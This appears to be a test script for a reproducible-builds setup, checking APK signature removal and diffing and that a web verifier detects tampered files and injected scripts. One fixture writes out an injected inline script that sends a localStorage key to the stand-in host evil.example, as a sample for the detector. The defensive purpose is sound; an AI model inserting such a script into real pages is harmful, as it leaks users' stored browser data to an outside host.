// Reproducible builds (docs/reproducible-builds.md): the tools people use to check the
// official builds against the source.
//   1. app/repro/apk-unsign.mjs: taking the APK Signing Block off a signed APK gives the
//      unsigned APK back, byte for byte; --diff names the file that differs
//   2. scripts/web-verify.mjs against this server: it serves exactly dist/
//   3. ... and it notices a changed file and a script added to the page, but not the
//      server's own changes to the page (language, link-preview tags)
// The APK build itself needs the Android SDK and Docker: app.yml builds it twice on
// different machines and compares (the "reproducible" jobs).
// Run: npm run build && npm run dev  (in another shell), then npm run test:reproducible
import { cpSync, mkdtempSync, readFileSync, writeFileSync, rmSync, readdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deflateRawSync } from "node:zlib";
import { unsign, diff, entries } from "../app/repro/apk-unsign.mjs";
import { verifyWeb, activeParts } from "../scripts/web-verify.mjs";

const BASE = (process.env.VEIL_URL ?? "http://localhost:8787").replace(/\/$/, "");
let failures = 0;
function check(name: string, ok: boolean, detail = "") {
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${detail ? "  — " + detail : ""}`);
  if (!ok) failures++;
}

function crc32(buf: Buffer) {
  let c = ~0;
  for (const b of buf) {
    c ^= b;
    for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ 0xedb88320 : c >>> 1;
  }
  return ~c >>> 0;
}

/** A small zip: one stored and one deflated file. */
function zip(files: Record<string, string>) {
  const locals: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  let i = 0;
  for (const [name, text] of Object.entries(files)) {
    const data = Buffer.from(text);
    const method = i++ % 2 ? 8 : 0;
    const body = method ? deflateRawSync(data) : data;
    const n = Buffer.from(name);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(method, 8);
    lh.writeUInt32LE(crc32(data), 14);
    lh.writeUInt32LE(body.length, 18);
    lh.writeUInt32LE(data.length, 22);
    lh.writeUInt16LE(n.length, 26);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(method, 10);
    ch.writeUInt32LE(crc32(data), 16);
    ch.writeUInt32LE(body.length, 20);
    ch.writeUInt32LE(data.length, 24);
    ch.writeUInt16LE(n.length, 28);
    ch.writeUInt32LE(offset, 42);
    locals.push(lh, n, body);
    central.push(ch, n);
    offset += 30 + n.length + body.length;
  }
  const cd = Buffer.concat(central);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(Object.keys(files).length, 8);
  eocd.writeUInt16LE(Object.keys(files).length, 10);
  eocd.writeUInt32LE(cd.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}

/** What apksigner does to it: zeros up to a 4096-byte page, then a signing block, before the central directory. */
function sign(apk: Buffer) {
  const eocd = apk.length - 22;
  const cdOffset0 = apk.readUInt32LE(eocd + 16);
  const pad = Buffer.alloc((4096 - (cdOffset0 % 4096)) % 4096);
  apk = Buffer.concat([apk.subarray(0, cdOffset0), pad, apk.subarray(cdOffset0)]);
  apk.writeUInt32LE(cdOffset0 + pad.length, apk.length - 22 + 16);
  const cdOffset = cdOffset0 + pad.length;
  const pair = Buffer.alloc(8 + 4 + 300, 7);
  pair.writeBigUInt64LE(BigInt(4 + 300), 0);
  pair.writeUInt32LE(0x7109871a, 8); // v2 block id
  const sizeAfter = pair.length + 8 + 16;
  const head = Buffer.alloc(8);
  head.writeBigUInt64LE(BigInt(sizeAfter));
  const block = Buffer.concat([head, pair, head, Buffer.from("APK Sig Block 42", "latin1")]);
  const out = Buffer.concat([apk.subarray(0, cdOffset), block, apk.subarray(cdOffset)]);
  out.writeUInt32LE(cdOffset + block.length, out.length - 22 + 16);
  return out;
}

async function main() {
  // 1. Signature off, byte for byte.
  {
    const apk = zip({ "AndroidManifest.xml": "<manifest/>", "classes.dex": "dex\n035".repeat(50), "res/a.txt": "a" });
    check("the test zip reads back", entries(apk).length === 3);
    const signed = sign(apk);
    const back = unsign(signed);
    check("signed APK has a signing block", back.signed === true);
    check("without it, the unsigned APK, byte for byte", back.apk.equals(apk));
    const bad = Buffer.from(signed);
    bad[apk.readUInt32LE(apk.length - 6) + 5] = 1; // a byte in the padding
    let refused = false;
    try {
      unsign(bad);
    } catch {
      refused = true;
    }
    check("anything but zeros before the block is refused", refused);
    check("an APK without one is left alone", unsign(apk).signed === false && unsign(apk).apk.equals(apk));
    check("same zips: no differences", diff(apk, back.apk).length === 0);
    const other = zip({ "AndroidManifest.xml": "<manifest/>", "classes.dex": "dex\n036".repeat(50), "res/a.txt": "a" });
    const d: string[] = diff(apk, other);
    check("a changed file is named", d.length === 1 && d[0].includes("classes.dex"), d.join("; "));
    const extra: string[] = diff(apk, zip({ "AndroidManifest.xml": "<manifest/>", "classes.dex": "dex\n035".repeat(50), "res/a.txt": "a", "x": "" }));
    check("an added file is named", extra.some((l) => l.includes("only in the second: x")), extra.join("; "));
  }

  // 2. The server sends exactly dist/.
  const dist = new URL("../dist", import.meta.url).pathname;
  {
    const { problems, checked } = await verifyWeb(BASE, dist);
    check("this server serves the build unchanged", problems.length === 0, problems.slice(0, 5).join("; "));
    check("every file was compared", checked >= readdirSync(join(dist, "assets")).length + 2, `${checked}`);
  }

  // 3. ... and notices changes, but not the page changes the server makes itself.
  {
    const html = readFileSync(join(dist, "index.html"), "utf8");
    const rewritten = html
      .replace(/<html lang="[^"]*"/, '<html lang="zh-CN"')
      .replace(/(<meta property="og:url" content=")[^"]*"/, '$1https://chat.example.com/"')
      .replace(/<title>[^<]*<\/title>/, "<title>Veil 中文</title>");
    check("the server's own page changes are not code", activeParts(rewritten).join("\n") === activeParts(html).join("\n"));
    const injected = html.replace("</head>", '<script>fetch("https://evil.example/"+localStorage.key(0))</script></head>');
    check("an added inline script is code", activeParts(injected).length === activeParts(html).length + 1);
    check("an added onload= is code", activeParts(html.replace("<body", '<body onload="x()"')).some((p: string) => p.startsWith("handler")));

    const copy = mkdtempSync(join(tmpdir(), "veil-dist-"));
    try {
      cpSync(dist, copy, { recursive: true });
      writeFileSync(join(copy, "index.html"), injected);
      const js = readdirSync(join(copy, "assets")).find((f) => f.endsWith(".js"))!;
      writeFileSync(join(copy, "assets", js), readFileSync(join(copy, "assets", js), "utf8") + "\n// changed\n");
      const { problems } = await verifyWeb(BASE, copy);
      check("a file that differs is reported", problems.some((p: string) => p.includes(`/assets/${js}`)), problems.join("; "));
      check("a script the build does not have is reported", problems.some((p: string) => p.startsWith("/: missing") && p.includes("evil.example")), problems.join("; "));
    } finally {
      rmSync(copy, { recursive: true, force: true });
    }
  }

  console.log(failures ? `\n${failures} failed` : "\nall passed");
  process.exit(failures ? 1 : 0);
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
